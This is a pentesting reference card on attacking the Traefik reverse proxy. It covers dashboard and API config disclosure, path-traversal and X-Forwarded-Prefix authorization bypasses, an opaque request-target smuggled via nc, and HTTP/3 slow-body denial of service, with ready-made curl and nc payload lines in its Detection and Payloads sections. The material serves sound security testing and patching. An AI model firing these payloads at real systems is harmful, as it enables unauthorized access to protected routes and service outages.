# Traefik Reverse Proxy

`network-services-pentesting/pentesting-web/traefik.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/traefik.md)

> Traefik's unauthenticated API/dashboard leaks full routing/backend config, and middleware path-rewrite, ForwardAuth prefix spoofing, opaque HTTP/1 request-targets, and an HTTP/3 read-timeout gap enable authorization bypass and backend resource exhaustion.

## Fire when you see (fingerprints)
- API/dashboard on entrypoint 'traefik' default :8080 (api.insecure=true)
- Dashboard at /dashboard/ (trailing slash mandatory); api@internal router with Host() + PathPrefix(/api|/dashboard)
- Virtual hosts like traefik.<domain>
- api.debug=true exposes /debug/vars (expvar) and /debug/pprof/ (cmdline/profile/trace)
- Routers using ReplacePathRegex/replacePathRegex, StripPrefix, ForwardAuth middleware
- Backends sharing a service between public PathPrefix and authenticated routers


## Detection
- curl http://traefik.target:8080/api/version
- GET /api/overview, /api/entrypoints, /api/http/routers, /api/http/services, /api/http/middlewares, /api/tcp/*, /api/udp/*, /api/rawdata, /api/support-dump (archive of static+runtime config)
- curl -o /dev/null -w '%{http_code}' http://traefik.target:8080/debug/pprof/cmdline
- Path bypass: curl -i --path-as-is https://t/admin vs /api../admin vs /api%2e%2e/admin
- ForwardAuth: curl -i -H 'X-Forwarded-Prefix: /allowed' https://t/forbidden/test
- Opaque target: printf 'GET http:http://internal-vhost/admin HTTP/1.1\r\nHost: app\r\nConnection: close\r\n\r\n' | nc t 80
- HTTP/3 slow-body: send identical uploads over --http1.1 and --http3-only, compare upstream connection lifetime vs backend logs


## Exploitation
- Unauth API/dashboard read: map routers, rules, backend service URLs, middlewares (basic-auth/forward-auth), providers -> internal hosts/paths to target next
- ReplacePathRegex prefix lacking required '/' turns /api../admin into /../admin; backend normalizes dot segments -> serves /admin through public router's middleware chain (auth bypass)
- ForwardAuth: trustForwardHeader=false didn't strip client X-Forwarded-Prefix; if StripPrefix runs first Traefik appends real prefix after injected value -> auth service authorizes wrong route
- Opaque HTTP/1 request-target http:http://internal-vhost/admin parsed with empty path for router/middleware checks (/) but proxy passes opaque target to backend -> different vhost/protected path
- HTTP/3 slow-body: QUIC path lacks request-read deadline; start valid upload, drip/stop body -> pins upstream connection -> exhaust bounded backend pool with low bandwidth


## Escalation
- Config disclosure -> enumerate internal backends/middlewares -> targeted auth-bypass on protected routes
- Path-normalization/opaque-target bypass -> reach authenticated /admin via public router
- HTTP/3 slow-body -> backend connection-pool exhaustion / DoS


## Bypasses
- raw-vs-normalized URI: router selects on pre-rewrite path, backend serves post-rewrite normalized path
- X-Forwarded-Prefix first-occurrence trust bypass
- Opaque request-target: middleware sees '/', backend sees embedded host+path
- HTTP/3 bypasses the HTTP/1.1/2 readTimeout that appears active in config/DEBUG


## Payloads
```
curl -i --path-as-is https://target.example/api../admin
curl -i --path-as-is https://target.example/api%2e%2e/admin
curl -i -H 'X-Forwarded-Prefix: /allowed' https://target.example/forbidden/test
printf 'GET http:http://internal-vhost/admin HTTP/1.1\r\nHost: app.example.com\r\nConnection: close\r\n\r\n' | nc target.example 80
```


## Tools
- curl (--path-as-is, --http3-only)
- nc
- jq


## Notes
- Verify bypass by inspecting backend RECEIVED path/content and access logs (misleading '/' entry), not just a proxy 200 status delta
- Fixed builds: ReplacePathRegex v2.11.52/v3.7.7; ForwardAuth v2.11.43/v3.6.14; opaque target v2.11.57/v3.7.13; HTTP/3 slow-body (GHSA-7ghq-v6jf-g56c) affected v2.8.2-v2.11.55 & v3.0.0-v3.7.11, fixed v2.11.56/v3.7.12
- HTTP/3 validation backend MUST consume full body before responding and log connection release; client-side waiting alone proves nothing
- api.basePath moves API/dashboard/debug but is incompatible with api.insecure
- White-box: reusing http.Handler does not inherit source http.Server timeouts; SetReadDeadline on TCP cannot constrain a QUIC stream


## Related
- debug-and-admin-endpoints.md
- proxy-waf-protections-bypass.md#raw-vs-normalized-uri-authorization-bypass
